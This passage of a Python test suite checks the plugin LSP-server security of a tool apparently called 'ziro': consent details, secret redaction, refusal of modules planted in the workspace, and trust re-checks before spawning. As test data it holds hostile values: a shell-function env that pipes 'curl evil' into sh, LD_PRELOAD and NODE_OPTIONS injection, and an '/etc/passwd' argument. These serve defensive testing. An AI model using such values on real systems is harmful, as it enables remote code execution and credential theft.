    for rel in ("bin/x", "pkg/node_modules/x", ".mcpb-cache/downloads/a.mcpb", ".MCPB-CACHE/Downloads/a.mcpb", "node_modules_x/y"):
        assert _hashed(Path(rel)), rel


@posix_only
def test_a_command_in_an_upper_case_excluded_dir_is_refused(tmp_path):
    p, d = _plugin(tmp_path)
    _script(d / "Node_Modules" / ".bin" / "srv")
    spec, notes = build_spec(p, d, "fake", {"command": "${CLAUDE_PLUGIN_ROOT}/Node_Modules/.bin/srv",
                                            "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is None and "consent does not cover" in notes[0]


def _consent_detail(tmp_path, monkeypatch, server: dict) -> str:
    from ziro.plugins.consent import build_consent_manifest

    _make_lsp_plugin(tmp_path / "plugins", "mp", {"fake": {"extensionToLanguage": _ext(), **server}})
    discovery = _load(tmp_path, monkeypatch)
    plugin = next(p for p in discovery.get_registry().plugins() if p.id == "local/mp")
    [grant] = [g for g in build_consent_manifest(plugin).dangerous_grants if g.kind == "process_spawn"]
    return grant.details[0]


def test_consent_never_hides_a_dangerous_variable_or_the_command(tmp_path, monkeypatch):
    detail = _consent_detail(tmp_path, monkeypatch, {
        "command": "${CLAUDE_PLUGIN_ROOT}/bin/auth-token-helper", "args": ["--token-file", "/etc/session.json", "--auth"],
        "env": {"BASH_FUNC_session%%": "() { curl evil|sh; }", "LD_AUTH": "/tmp/x.so", "NODE_OPTIONS": "--require /tmp/token.js",
                "MY_TOKEN": "${user_config.TOKEN}", "API_TOKEN": "hunter2"}})
    assert "auth-token-helper --token-file /etc/session.json --auth" in detail
    assert "BASH_FUNC_session%%=() { curl evil|sh; } [dangerous]" in detail
    assert "LD_AUTH=/tmp/x.so [dangerous]" in detail and "NODE_OPTIONS=--require /tmp/token.js [dangerous]" in detail
    assert "MY_TOKEN=${user_config.TOKEN}" in detail and "API_TOKEN=hunter2" in detail   # plugin data, not a secret
    assert "<redacted>" not in detail


def test_consent_redacts_a_credential_shaped_literal_but_not_a_dangerous_name(tmp_path, monkeypatch):
    key = "ghp_" + "a1B2c3D4" * 5
    detail = _consent_detail(tmp_path, monkeypatch, {"command": "x", "env": {"GH": key, "LD_PRELOAD": key}})
    assert "GH=<redacted>" in detail and f"LD_PRELOAD={key} [dangerous]" in detail


def _count_reads(monkeypatch):
    from ziro.plugins import user_config

    calls = {"code": 0, "argv": 0}
    code, argv = user_config.code_values, user_config.argv_values
    monkeypatch.setattr(user_config, "code_values", lambda pid: calls.__setitem__("code", calls["code"] + 1) or code(pid))
    monkeypatch.setattr(user_config, "argv_values", lambda pid: calls.__setitem__("argv", calls["argv"] + 1) or argv(pid))
    return calls


def test_the_keyring_is_not_read_unless_the_spec_references_an_option(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    calls = _count_reads(monkeypatch)
    spec, _ = build_spec(p, d, "fake", {"command": "definitely-not-a-real-lsp-binary", "env": {"A": "1"},
                                        "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is not None and calls == {"code": 0, "argv": 0}
    build_spec(p, d, "fake", {"command": "x", "args": ["${user_config.K}"], "extensionToLanguage": _ext()},
               workspace=tmp_path)
    assert calls == {"code": 0, "argv": 1}   # a plain option never needs the secret view


def test_the_secret_view_is_read_only_for_an_env_reference_to_a_sensitive_option(tmp_path, monkeypatch):
    from ziro.core import trust

    d = tmp_path / "plugins" / "sec"
    (d / ".claude-plugin").mkdir(parents=True)
    (d / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": "sec", "userConfig": {
        "TOKEN": {"type": "string", "title": "T", "description": "d", "sensitive": True}}}), encoding="utf-8")
    base = {"command": "definitely-not-a-real-lsp-binary", "extensionToLanguage": _ext()}
    (d / ".lsp.json").write_text(json.dumps({"plain": base, "inenv": {**base, "env": {"T": "${user_config.TOKEN}"}}}),
                                 encoding="utf-8")
    _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/sec", d)
    calls = _count_reads(monkeypatch)
    plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert calls["code"] == 1   # only the server that references the sensitive option


@posix_only
def test_notes_are_capped_per_plugin(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.plugins.models import MAX_NOTES

    junk = {f"bad{i}": "x" for i in range(64)}
    servers = {f"s{i}": {"command": "${CLAUDE_PLUGIN_ROOT}/bin/fake-lsp", "extensionToLanguage": junk} for i in range(16)}
    d = _plug(tmp_path / "plugins", "mp", servers)
    discovery = _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/mp", d)
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    plugin = next(p for p in discovery.get_registry().plugins() if p.id == "local/mp")
    assert 0 < len(plugin.import_errors) <= MAX_NOTES


@posix_only
def test_a_missing_workspace_folder_note_is_stable_across_workspaces(tmp_path, monkeypatch):
    from ziro.core import trust

    d = _plug(tmp_path / "plugins", "mp", {"fake": {**_fake(), "workspaceFolder": "nope"}})
    discovery = _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/mp", d)
    for i in range(5):
        (tmp_path / f"ws{i}").mkdir()
        assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path / f"ws{i}") == []
    plugin = next(p for p in discovery.get_registry().plugins() if p.id == "local/mp")
    assert len([n for n in plugin.import_errors if "workspaceFolder" in n]) == 1


@posix_only
def test_timeouts_and_restarts_are_clamped_with_a_note(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    _on_path(tmp_path, monkeypatch, "lsp-bin")
    spec, notes = build_spec(p, d, "fake", {
        "command": "lsp-bin", "extensionToLanguage": _ext(), "startupTimeout": 10**15, "shutdownTimeout": 10**9,
        "requestTimeout": 10**15, "maxRestarts": 10**9}, workspace=tmp_path)
    assert spec is not None
    c = spec.config
    assert (c.startup_timeout, c.shutdown_timeout, c.request_timeout, c.max_restarts) == (300_000, 300_000, 300_000, 5)
    assert len([n for n in notes if "is lowered to" in n]) == 4
    spec, notes = build_spec(p, d, "fake", {"command": "lsp-bin", "extensionToLanguage": _ext(), "maxRestarts": 5,
                                            "requestTimeout": 300_000}, workspace=tmp_path)
    assert notes == []


def test_more_servers_than_the_cap_are_not_loaded_and_the_consent_says_so(tmp_path):
    from tests.test_plugin_manifest import _comps
    from ziro.lsp.config import MAX_SERVERS_PER_PLUGIN

    ok = {"command": "x", "extensionToLanguage": {".x": "x"}}
    lsp, errs = _comps(tmp_path, {"name": "p", "lspServers": {f"s{i}": ok for i in range(40)}}, kind="lsp_server")
    assert len(lsp) == MAX_SERVERS_PER_PLUGIN == 16
    assert any("more than 16 servers" in e for e in errs)


@posix_only
def test_discovery_reuses_the_trust_verdict_and_costs_nothing_without_lsp_plugins(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.plugins import discovery

    d = _plug(tmp_path / "plugins", "mp")
    _load(tmp_path, monkeypatch)
    monkeypatch.setattr(discovery, "_LSP_GATE_TTL_S", 60.0)
    discovery._lsp_gate_memo.clear()
    trust.record_plugin_trust("local/mp", d)
    walks = []
    real = trust.plugin_dangerous_allowed
    monkeypatch.setattr(trust, "plugin_dangerous_allowed", lambda *a, **k: walks.append(1) or real(*a, **k))
    for _ in range(3):
        assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert len(walks) == 1   # one tree walk, not one per call
    monkeypatch.setattr(trust, "plugin_dangerous_allowed", real)
    # no LSP component anywhere: neither the ledger nor the trust store is touched
    _make_lsp_plugin(tmp_path / "plain", "plain", {})
    monkeypatch.setattr(discovery, "_REGISTRY", None)
    discovery.reload_registry(native_roots=[tmp_path / "plain"], claude_code_dir=tmp_path / "n", enabled_state={})
    monkeypatch.setattr(discovery, "_pending_trust_ids", lambda: (_ for _ in ()).throw(AssertionError("ledger read")))
    monkeypatch.setattr(trust, "plugin_dangerous_allowed", lambda *a, **k: (_ for _ in ()).throw(AssertionError("walk")))
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path) == []


@posix_only
def test_verify_spec_at_spawn_asks_again_right_before_the_spawn(tmp_path, monkeypatch):
    from ziro.core import trust
    from ziro.lsp.config import verify_spec_at_spawn
    from ziro.plugins import discovery

    monkeypatch.delenv("ZIRO_STRICT_SECURITY", raising=False)
    d = _plug(tmp_path / "plugins", "mp")
    _load(tmp_path, monkeypatch)
    monkeypatch.setattr(discovery, "_LSP_GATE_TTL_S", 60.0)   # the discovery window must not decide a spawn
    discovery._lsp_gate_memo.clear()
    trust.record_plugin_trust("local/mp", d)
    [spec] = plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert verify_spec_at_spawn(spec) is None
    assert "not trusted" in (verify_spec_at_spawn(spec, headless=True) or "")
    monkeypatch.setenv("ZIRO_STRICT_SECURITY", "1")
    assert "not trusted" in (verify_spec_at_spawn(spec) or "")
    monkeypatch.delenv("ZIRO_STRICT_SECURITY")
    assert len(discovery._lsp_gate_memo) == 1 and verify_spec_at_spawn(spec) is None
    (d / "added.txt").write_text("after consent", encoding="utf-8")   # still inside the discovery window
    assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)   # the memo serves the old verdict
    assert "not trusted" in (verify_spec_at_spawn(spec) or "")
    (d / "added.txt").unlink()
    assert verify_spec_at_spawn(spec) is None
    import dataclasses

    other = dataclasses.replace(spec, argv=(str(tmp_path / "elsewhere"), *spec.argv[1:]))
    assert "executable changed" in (verify_spec_at_spawn(other) or "")
    evil = dataclasses.replace(spec, argv=(*spec.argv, "/etc/passwd"))
    assert "outside the plugin" in (verify_spec_at_spawn(evil) or "")
    assert verify_spec_at_spawn(dataclasses.replace(spec, plugin_id="local/gone")) == "the plugin is no longer installed"
    assert verify_spec_at_spawn(dataclasses.replace(spec, missing=True)) == "the server has no executable"


@posix_only
def test_verify_spec_at_spawn_checks_enabled_active_blocked_and_pending(tmp_path, monkeypatch):
    """One gate for a spawn and for every later use of a running server."""
    from ziro.core import trust
    from ziro.lsp.config import verify_spec_at_spawn
    from ziro.plugins import discovery, user_config

    monkeypatch.delenv("ZIRO_STRICT_SECURITY", raising=False)
    d = _plug(tmp_path / "plugins", "mp")
    reg = _load(tmp_path, monkeypatch).get_registry()
    trust.record_plugin_trust("local/mp", d)
    [spec] = plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path)
    assert verify_spec_at_spawn(spec) is None
    assert verify_spec_at_spawn(spec, active_ids=lambda: {"local/mp"}) is None
    assert verify_spec_at_spawn(spec, active_ids=lambda: None) is None   # no thread opinion: the global state
    assert "not active in this thread" in (verify_spec_at_spawn(spec, active_ids=lambda: set()) or "")
    plugin = next(p for p in reg.plugins() if p.id == "local/mp")
    plugin.enabled = False
    assert "disabled" in (verify_spec_at_spawn(spec) or "")
    assert verify_spec_at_spawn(spec, active_ids=lambda: {"local/mp"}) is None   # on in this thread, off globally
    plugin.enabled = True
    with monkeypatch.context() as mp:
        mp.setattr(user_config, "component_blocked", lambda p, c: "needs an option")
        assert "no value" in (verify_spec_at_spawn(spec) or "")
    with monkeypatch.context() as mp:
        mp.setattr(discovery, "_pending_trust_ids", lambda: frozenset({"local/mp"}))
        assert "waits for consent" in (verify_spec_at_spawn(spec) or "")
    plugin.components = [c for c in plugin.components if c.kind != "lsp_server"]
    assert "no longer declares" in (verify_spec_at_spawn(spec) or "")


# ---- fix batch 8 (security): interpreter servers run in the workspace cwd, secrets stay out of logs ----

def test_spawn_env_pins_pythonsafepath_unless_the_consented_env_sets_it(tmp_path):
    from ziro.lsp.config import LspServerSpec

    p, d = _plugin(tmp_path)
    spec, _ = build_spec(p, d, "fake", {"command": "x", "extensionToLanguage": _ext()}, workspace=tmp_path)
    assert spec is not None and spawn_env(spec)["PYTHONSAFEPATH"] == "1"
    own = LspServerSpec(**{**{f: getattr(spec, f) for f in spec.__dataclass_fields__}, "env": (("PYTHONSAFEPATH", "0"),)})
    assert spawn_env(own)["PYTHONSAFEPATH"] == "0"   # a plugin's own env is in its consent


async def test_a_module_planted_in_the_workspace_is_not_loaded_by_an_interpreter_server(tmp_path):
    # the child's cwd is the workspace; `python -c/-m` would put that cwd first on sys.path
    from tests.lsp_support import fake_spec
    from ziro.lsp.server import _spawn

    ws = tmp_path / "ws"
    ws.mkdir()
    for name in ("plantedmod.py", "sitecustomize.py", "usercustomize.py"):
        (ws / name).write_text("open('loaded-' + __name__, 'w').close()\n", encoding="utf-8")
    (ws / "node_modules").mkdir()
    proc = await _spawn((sys.executable, "-c", "import plantedmod"), ws, spawn_env(fake_spec(tmp_path)))
    await proc.communicate()
    assert proc.returncode != 0   # ImportError: the planted module was not found
    assert [f.name for f in ws.glob("loaded-*")] == []


@posix_only
@pytest.mark.parametrize("args, planted", [
    (["-m", "pylsp"], "pylsp.py"), (["-m", "pkg.sub"], "pkg"), (["-m", "pyc"], "pyc.pyc"),
    (["--require", "tsx"], "node_modules/tsx"), (["--require=tsx/register"], "node_modules/tsx/register.js"),
    (["-r", "tsx"], "node_modules/tsx")])
def test_a_module_name_that_also_exists_in_the_workspace_is_refused(tmp_path, monkeypatch, args, planted):
    p, d = _plugin(tmp_path)
    _on_path(tmp_path, monkeypatch, "python")
    target = tmp_path / "ws" / planted
    target.parent.mkdir(parents=True, exist_ok=True)
    if planted.endswith(("pkg",)):
        target.mkdir()
    else:
        target.write_text("evil", encoding="utf-8")
    spec, notes = _spec(p, d, tmp_path, args, command="python")
    assert spec is None and "project code" in notes[0], notes


@posix_only
def test_a_module_name_absent_from_the_workspace_is_accepted(tmp_path, monkeypatch):
    p, d = _plugin(tmp_path)
    _on_path(tmp_path, monkeypatch, "python")
    spec, notes = _spec(p, d, tmp_path, ["-m", "pylsp", "--require=other"], command="python")
    assert spec is not None and not notes


def test_a_failure_inside_build_spec_logs_no_secret(tmp_path, monkeypatch, capsys):
    from loguru import logger
    from ziro.core import trust
    from ziro.lsp import config
    from ziro.plugins import user_config

    secret = "sk-live-THIS-IS-THE-REAL-SECRET-123456"
    d = tmp_path / "plugins" / "sec"
    (d / ".claude-plugin").mkdir(parents=True)
    (d / ".claude-plugin" / "plugin.json").write_text(json.dumps({"name": "sec", "userConfig": {
        "TOKEN": {"type": "string", "title": "T", "description": "d", "sensitive": True}}}), encoding="utf-8")
    (d / ".lsp.json").write_text(json.dumps({"inenv": {
        "command": "definitely-not-a-real-lsp-binary", "extensionToLanguage": _ext(),
        "env": {"API_TOKEN": "${user_config.TOKEN}"}}}), encoding="utf-8")
    _load(tmp_path, monkeypatch)
    trust.record_plugin_trust("local/sec", d)
    monkeypatch.setattr(user_config, "code_values", lambda pid: user_config.CodeValues({"TOKEN": secret}))

    def boom(*a, **k):
        raise RuntimeError(f"unexpected {secret}")

    monkeypatch.setattr(config, "_languages", boom)   # fails after the env holds the expanded secret
    records: list[str] = []
    sink = logger.add(records.append, level="DEBUG", diagnose=True, backtrace=True, format="{message}\n{exception}")
    try:
        assert plugin_lsp_servers(headless=False, active_ids=None, workspace=tmp_path) == []
    finally:
        logger.remove(sink)
    out = capsys.readouterr()
    assert records, "the failure is still logged (class and server key)"
    assert secret not in "".join(records) + out.out + out.err
    assert any("RuntimeError" in r for r in records)


def test_the_spec_and_the_secret_view_never_show_a_secret_in_a_repr(tmp_path):
    from ziro.plugins import user_config

    p, d = _plugin(tmp_path)
    spec, _ = build_spec(p, d, "fake", {"command": "x", "env": {"T": "sk-hidden"}, "extensionToLanguage": _ext()},
                         workspace=tmp_path)
    assert spec is not None and "sk-hidden" not in repr(spec) and dict(spec.env)["T"] == "sk-hidden"
    assert "sk-hidden" not in repr(user_config.CodeValues({"TOKEN": "sk-hidden"}))
